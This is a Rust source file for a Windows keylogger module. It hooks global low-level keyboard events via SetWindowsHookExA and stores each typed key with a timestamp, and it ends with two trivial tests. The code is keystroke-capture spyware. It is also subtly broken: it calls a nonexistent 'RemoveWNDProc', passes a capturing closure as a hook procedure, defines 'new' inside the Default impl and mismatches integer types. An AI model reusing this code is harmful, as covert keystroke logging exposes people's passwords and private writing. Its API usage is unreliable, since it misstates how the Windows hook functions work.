// Keylogger module for capturing typed keystrokes.
// Uses Windows API (user32) for global keyboard event monitoring.
use std::sync::{Arc, Mutex};
use windows_sys::Win32::UI::WindowsAndMessaging::{
    SetWindowsHookExA, WH_KEYBOARD_LL, CallNextHookEx, GetMessageA, MSG, PeekMessageA,
    TranslateMessage, DispatchMessageA, RemoveWNDProc, GetMessageW, WNDPROC,
};
use windows_sys::Win32::UI::Input::KeyboardAndMouse::{
    MapVirtualKeyA, KBDLLHOOKSTRUCT, LOWORD, HIWORD,
};
use windows_sys::Win32::Foundation::{BOOL, LPARAM, LRESULT};

#[derive(Debug, Clone)]
pub struct KeylogEntry {
    pub timestamp: chrono::DateTime<chrono::Local>,
    pub key_code: u16,
    pub virtual_key_code: u16,
    pub scan_code: u32,
    pub flags: u32,
    pub is_extended: bool,
}

pub struct Keylogger {
    enabled: Arc<Mutex<bool>>,
    entries: Arc<Mutex<Vec<KeylogEntry>>>,
    hook_id: Option<u32>,
}

impl Default for Keylogger {
    fn default() -> Self {
        Self::new()
    }

    fn new() -> Self {
        Self {
            enabled: Arc::new(Mutex::new(true)),
            entries: Arc::new(Mutex::new(Vec::new())),
            hook_id: None,
        }
    }
}

impl Keylogger {
    pub fn set_enabled(&self, enabled: bool) {
        *self.enabled.lock().unwrap() = enabled;
    }

    pub fn is_enabled(&self) -> bool {
        *self.enabled.lock().unwrap()
    }

    pub fn get_entries(&self) -> Vec<KeylogEntry> {
        self.entries.lock().unwrap().clone()
    }

    pub fn clear_entries(&self) {
        self.entries.lock().unwrap().clear();
    }

    pub fn install(&mut self) -> Result<(), Box<dyn std::error::Error>> {
        if self.hook_id.is_some() {
            return Ok(());
        }

        // Create a callback that captures keyboard events
        let enabled = Arc::clone(&self.enabled);
        let entries = Arc::clone(&self.entries);

        let callback: WNDPROC = Some(move |msg: MSG, _wparam: LPARAM, _lparam: LPARAM| -> LRESULT {
            if *enabled.lock().unwrap() {
                // Extract keyboard event data from lParam
                let kbd_struct = unsafe { *(kbd_struct_from_lparam(_lparam) as *const KBDLLHOOKSTRUCT) };

                // Get key character (ASCII value)
                let ascii = unsafe {
                    MapVirtualKeyA(kbd_struct.vkCode, 0x1)
                };

                // Determine if it's a key press or release
                let is_press = HIWORD(kbd_struct.flags) == 0;

                // Build the key character
                let char_value = if is_press {
                    // Get the character from the key code
                    let char_code = ascii as u8;
                    if char_code > 0 && char_code <= 127 {
                        Some(char_code)
                    } else {
                        None
                    }
                } else {
                    None
                };

                // Record the entry
                if let Some(entry) = char_value {
                    let timestamp = chrono::Utc::now().with_timezone(&chrono::Local);
                    let entry = KeylogEntry {
                        timestamp,
                        key_code: kbd_struct.vkCode,
                        virtual_key_code: ascii,
                        scan_code: kbd_struct.scanCode,
                        flags: kbd_struct.flags,
                        is_extended: HIWORD(kbd_struct.flags) != 0,
                    };
                    let mut entries = entries.lock().unwrap();
                    entries.push(entry);
                }
            }

            unsafe { CallNextHookEx(None, msg.msg, _wparam, _lparam) }
        });

        // Install the keyboard hook
        let hook_id = unsafe {
            SetWindowsHookExA(
                WH_KEYBOARD_LL,
                callback,
                None,
                0,
            )
        };

        self.hook_id = Some(hook_id);
        Ok(())
    }

    pub fn uninstall(&mut self) {
        if let Some(id) = self.hook_id.take() {
            unsafe {
                RemoveWNDProc(None, id as WNDPROC);
            }
        }
    }
}

/// Helper function to extract KBDLLHOOKSTRUCT from LPARAM
fn kbd_struct_from_lparam(lparam: LPARAM) -> *const KBDLLHOOKSTRUCT {
    // The lParam for WH_KEYBOARD_LL contains a pointer to KBDLLHOOKSTRUCT
    let ptr = unsafe { lparam.0 as *mut KBDLLHOOKSTRUCT };
    ptr
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_default_keylogger() {
        let logger = Keylogger::default();
        assert_eq!(logger.is_enabled(), true);
    }

    #[test]
    fn test_set_enabled() {
        let logger = Keylogger::new();
        logger.set_enabled(false);
        assert_eq!(logger.is_enabled(), false);
        logger.set_enabled(true);
        assert_eq!(logger.is_enabled(), true);
    }
}
